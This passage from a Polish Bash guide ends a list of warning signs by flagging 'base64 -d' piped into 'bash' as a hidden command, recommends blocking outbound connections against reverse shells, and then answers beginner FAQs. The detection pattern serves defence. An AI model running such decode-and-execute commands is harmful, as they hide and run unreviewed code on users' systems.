- **`base64 -d`, po którym następuje `bash`**: ktoś ukrywa komendę.

Zablokuj też wychodzące połączenia, których serwer nie potrzebuje. To środek, który zatrzyma najwięcej reverse shelli przy najmniejszym nakładzie pracy.

## Często zadawane pytania o Bash

### Czy Bash to język programowania?

To powłoka z językiem skryptowym w środku: ma zmienne, warunki, pętle i funkcje. Świetnie nadaje się do składania innych programów w całość. Do złożonych obliczeń albo danych strukturalnych lepszy będzie Python.

### Jaka jest różnica między shellem a Bashem?

Shell to kategoria, Bash to jeden z jej przedstawicieli. Zsh, Fish i `sh` też są powłokami.

### Co oznacza -f w if w Bashu?

Sprawdza, czy ścieżka istnieje i jest zwykłym plikiem. `if [ -f /etc/passwd ]` jest prawdziwe, a dla `/etc` fałszywe, bo to folder: dla folderu użyj `-d`.

### Jak otworzyć Bash w kontenerze Docker?

Poleceniem `docker exec -it <CONTAINER> bash`. Jeśli odpowie, że `bash` nie istnieje, obraz jest okrojony: użyj `docker exec -it <CONTAINER> sh`.

### Jak stworzyć alias w Bashu?

Wpisz `alias ll='ls -la'`. Działa do zamknięcia terminala. Żeby zostało, dopisz tę samą linię na końcu `~/.bashrc` i otwórz nowy terminal.

### Jak wrócić do Basha, jeśli używam Zsh?

Żeby spróbować, wpisz `bash`, a wrócisz poleceniem `exit`. Żeby zmienić powłokę na stałe, użyj `chsh -s /bin/bash`, potem wyloguj się i zaloguj ponownie.

## Źródła

- [bash(1) - Linux manual page](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Install WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
